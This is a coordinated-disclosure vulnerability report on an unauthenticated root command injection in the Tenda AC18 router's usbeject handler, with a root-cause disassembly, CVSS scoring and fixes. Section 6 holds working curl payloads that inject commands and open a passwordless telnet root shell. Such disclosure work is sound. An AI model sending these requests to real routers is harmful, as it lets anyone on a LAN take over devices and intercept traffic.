# Vulnerability Report — Unauthenticated OS Command Injection in the Tenda AC18 Router (appdc / usbeject)

> Intended recipients: Tenda (Shenzhen Jixiang Tenda Technology Co., Ltd.) security team / CNVD / MITRE.
> Status: **not publicly disclosed**. Under coordinated disclosure — please do not redistribute.
> Screenshot placeholders: §6 references evidence images stored alongside this document.

---

## 1. Summary

An unauthenticated OS command injection in the local auxiliary web service (nginx on TCP 8180 backed by the FastCGI program `app_data_center`) of the Tenda AC18 router. The service's only authentication logic checks whether the URL carries a `;stok=` route prefix; requests without the prefix skip validation entirely and are dispatched directly. The `usbeject` handler passes the attacker-controlled `dev_name` parameter into `system()` without any filtering. **Any host on the same LAN can execute arbitrary commands as root with a single credential-less HTTP GET request.** Dynamically verified on live hardware (official firmware V15.03.05.05_multi): one request spawned `telnetd -l /bin/sh`, yielding a passwordless root shell reachable from the entire LAN.

## 2. Affected Products

| Product | Firmware | Verification status |
|---|---|---|
| Tenda AC18 (AC18V1.0BR, hardware V1.0) | `V15.03.05.05_multi` (US retail build) | **Fully verified dynamically on live hardware** (unauthenticated → root command execution → root shell), reproduced 3 times including after full device reboots |
| Tenda AC18 (AC18V1.0BR) | `V15.03.05.19` (CN build 6318) | Same handler and same authentication gate confirmed statically at instruction level |

The vulnerable component is the preinstalled `/usr/bin/app_data_center` (behind nginx :8180), an exposure surface independent of the main management interface (GoAhead httpd on TCP 80). Other product lines sharing the same nginx/FastCGI backend (models using the same app_data_center architecture) may also be affected; we recommend the vendor audit them.

## 3. Vulnerability Classification

- **Primary CWE-78** — Improper Neutralization of Special Elements used in an OS Command ("OS Command Injection")
- Related **CWE-306** — Missing Authentication for Critical Function (no validation whatsoever when the `;stok=` prefix is absent)

## 4. Technical Analysis

All addresses below were re-verified by disassembling the live-device `/usr/bin/app_data_center` (not stripped, ELF32 ARM, SHA-256 `0b4338dc74906719924d62e99887be42a8d01eba3848fe9a44162072e791c807`, 115,064 B); every step can be replayed instruction by instruction.

### 4.1 Attack surface

```
http://<device>:8180/cgi-bin/luci/usbeject?dev_name=<payload>
```

The `/cgi-bin/luci/` location of nginx :8180 forwards to FastCGI at 127.0.0.1:8188 (**no auth_basic, no allow/deny**); `app_data_center` is launched as **root** via spawn-fcgi and contains a built-in FastCGI accept loop (`main` @0x9f04), accepting both GET (QUERY_STRING) and POST.

### 4.2 Root cause of the missing authentication (stok gate in `main`, @0xa0f0–0xa1e0)

```c
char *p = SCRIPT_NAME + 14;                 // 0xa108  skip "/cgi-bin/luci/"
if (memcmp(p, ";stok=", 6) == 0) {          // 0xa124  existence-of-prefix check only
    ... parse token and validate (sub_11AAC) ...
} else {
    stok = NULL;                            // 0xa184  the validation function is never called
}
dispatcher(route, stok, params, resp);      // 0xa1d0  prefix-less requests fall straight through
```

Authentication is replaced by a "routing-style convention": the App-page routes are expected to carry `;stok=`, but an attacker simply omits the prefix and skips all validation. The dispatcher (@0x9de8) routes on the last URL segment: `usbeject` → `process_datamanage_usbeject` (@0xa6e8).

### 4.3 Root cause of the injection (process_datamanage_usbeject @0xa6e8)

```c
char *dev_name = getparam(params, "dev_name");      // 0xa728
if (dev_name == NULL || dev_name[0] == '\0')         // 0xa76c/0xa784 only precondition: non-empty
    return 3;
update_usblist_conf(dev_name);                       // 0xa78c  harmless side effect (drops matching
                                                     //         lines from the USB volume list)
char buf[0x800];
snprintf(buf, 0x800,
         "cfm post netctrl 51?op=3,string_info=%s",  // fmt @0x1af04
         dev_name);                                  // 0xa7b0  zero filtering / zero escaping
system(buf);                                         // 0xa7c0  PLT resolution confirms system()
```

The parameter-parsing layer (@0x998c) first splits on `&`/`=`, then applies a standard `%XX` URL decode (@0x9c40, in-place write-back, no blacklist of any kind); `%3B`→`;` reaches the value without attenuation. Between `dev_name` entering the function and `system()` there is **no filtering call at all** (no strpbrk/strchr metacharacter checks, no whitelist, no substitution). The `action=fdel` branch result is a dead store; the minimal exploit request needs only the `dev_name` parameter.

### 4.4 End-to-end data flow (live PoC example)

```
URL:   /cgi-bin/luci/usbeject?dev_name=x%3Bsleep%205%3B
         │ nginx :8180 (unauthenticated) → FastCGI 127.0.0.1:8188
         ▼
decode: dev_name = "x;sleep 5;"                (%3B→";", %20→space)
         ▼
build:  snprintf(buf,0x800,"cfm post netctrl 51?op=3,string_info=x;sleep 5;")
         ▼
exec:   system(buf) → sh parses three commands:
        [cfm post netctrl 51?op=3,string_info=x] ; [sleep 5] ; []
                                        └─ attacker-injected segment, executed as root
```

## 5. Attack Scenario and Impact

1. The attacker is on the same LAN as the device (wired access or an associated wireless client); **no credentials, no user interaction, and no knowledge of the administrator password are required**.
2. The attacker sends a single HTTP GET (as in §4.4, replacing `sleep 5` with any command).
3. The device executes the injected command as root. In live testing, the single request `x;telnetd -l /bin/sh;` produced a passwordless root shell reachable from the entire LAN segment (`0.0.0.0:23` LISTEN; the `telnetd` process owned by root).

Impact (limited to what the live evidence supports):

- **Complete device takeover**: arbitrary root commands = read/write access to the configuration store (cfm/nvram), exfiltration of the WiFi passphrase and all configuration, traffic interception/tampering, disabling of security features;
- Combined with the missing firmware-signature verification in the device's upgrade chain (reported separately), **firmware-level persistence** is achievable;
- The response is always `{"code":0,"msg":"Success"}` — no logs, no alerts, and port 8180 is never indicated anywhere in the management UI: **invisible to the user**;
- The injection itself does not survive a reboot, but the attacker can regain root at any time by re-sending a single request (a stable on-demand primitive).

## 6. PoC and Evidence (live hardware, isolated lab network)

### 6.1 Minimal PoC

```sh
# Timing proof (non-destructive): baseline vs injected "sleep 5"
curl -o /dev/null -s -w "%{time_total}s\n" \
  "http://192.168.0.1:8180/cgi-bin/luci/usbeject?dev_name=x"
# → 0.02s
curl -o /dev/null -s -w "%{time_total}s\n" \
  "http://192.168.0.1:8180/cgi-bin/luci/usbeject?dev_name=x%3Bsleep%205%3B"
# → 5.05s   (+5s = the injected command executed independently)

# Functional proof: one credential-less GET → root shell
curl "http://192.168.0.1:8180/cgi-bin/luci/usbeject?dev_name=x%3Btelnetd%20-l%20/bin/sh%3B"
# → {"code":0,"msg":"Success"}; then "telnet 192.168.0.1" drops straight into "#"(root), no password prompt
```

### 6.2 Running the experiment

Using the accompanying script (a single terminal runs the whole attack phase):
```
python scripts/ac18_cve_poc_screenshot.py
```

#### [1] ATTACK PHASE — four HTTP GET requests (no cookie, no login stok token required)

This vulnerability is **unauthenticated**: it can be exploited without logging into the router's management interface. `;` is the shell command separator; URL-encoded it is `%3B`. Its role in the payload: `x` is the original parameter content, and everything after the semicolon is the attacker's own system command appended to it.

1. **1a baseline — `dev_name=x`**
   A normal request with no injection. Returns `{"code":0,"msg":"Success"}` in 0.026s.
   Purpose: establish that the endpoint works normally and record the normal response time as the comparison baseline.
2. **1b timing probe — `dev_name=x;sleep 5;`**
   Injects `sleep 5`, making the system sleep for 5 seconds.
   The response time becomes 5.024s — matching the injected sleep exactly.
   ✅ Proof: the backend concatenated the `dev_name` content directly into a shell command and executed it — **command injection confirmed** (the classic time-based blind verification).
3. **1c root shell — open a telnet backdoor: `dev_name=x;telnetd -l /bin/sh;`**
   The injected command starts `telnetd` bound to `/bin/sh`.
   Meaning: the telnet service is started, and anyone connecting gets a shell directly.
   The endpoint still returns success while the telnet service is quietly started in the background, listening on port 23.
4. **1d marker write — leave forensic evidence on disk**

```
dev_name=x;echo PWNED-BY-USBEJECT-CI uptime=$(cat /proc/uptime) > /tmp/pwned_by_usbeject.txt;
```

![alt text](image-2.png)

#### [2] ROOT SHELL EVIDENCE — forensic collection from the telnet root shell

The script automatically connects to `telnet 192.168.0.1 23` and **enters the shell directly, without any password**; the prompt is `~ #`

> `#` in Linux denotes root (superuser) privileges; an unprivileged user would normally see `$`.

Several forensic commands are executed in sequence:

1. `cat /tmp/pwned_by_usbeject.txt`
   Reads back the content written by the injected command: `PWNED-BY-USBEJECT-CI uptime=62279.10 123755.75`
   Confirms the file exists and the injected command really executed.
2. `ls -l /tmp/pwned_by_usbeject.txt`
   Shows the file owner: `root root` — the file was created with root privileges.
3. `ps | grep telnetd`
   Shows the process `21617 root telnetd -l /bin/sh`
   The telnetd process is running as user root.
4. `netstat -ltn | grep :23`
   Shows `0.0.0.0:23 LISTEN`
   Port 23 is listening on **all interfaces** — every other host on the LAN can connect to this telnet backdoor.

ss
## 7. CVSS 3.1 Assessment

Proposed vector: `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` (**8.8 High**)

- **AV:A** — the attack surface is the LAN-side auxiliary web port (8180);
- **PR:N / UI:N** — **no credentials and no user interaction required** (in contrast to the form-handler vulnerabilities on the main port 80 interface);
- **C/I/A all High** — arbitrary command execution as root allows complete device takeover and interception of all traversing traffic;
- Low attack complexity (single request, fixed payload, sub-100-millisecond effect).

## 8. Remediation Recommendations

**Vendor:**
1. All business routes of `app_data_center` (`request`/`usblist`/`usbeject`/`download`/`stok` — five routes sharing the same authentication gate) must **validate the session token unconditionally**; the "no `;stok=` prefix in the URL means skip validation" logic must be removed;
2. External input such as `dev_name` must never be concatenated into `system()`/`popen()`. Where the `cfm` CLI must be invoked, use a parameterized interface or an execve argument array instead;
3. Audit the remaining references to `dev_name` within the same binary (e.g., `process_datamanage_usblist`) and the appdc copies shipped in other models sharing this architecture.

**Users (interim mitigation):**
- This is a pre-authentication vulnerability; changing the admin password does not mitigate it. Keep the device on a segment unreachable from untrusted networks, block access to TCP 8180 on the upstream firewall, and watch for unexpected listeners on TCP 23.



## 9. Researcher Statement

This vulnerability was discovered during academic firmware-security research (a firmware update-graph recovery project). All experiments were performed on researcher-owned hardware in an isolated lab network; no third-party systems were involved. After verification, the device was restored to a clean state running official firmware. The PoC is disclosed at the methodology level only (a single HTTP request) and contains no weaponized payload.

---
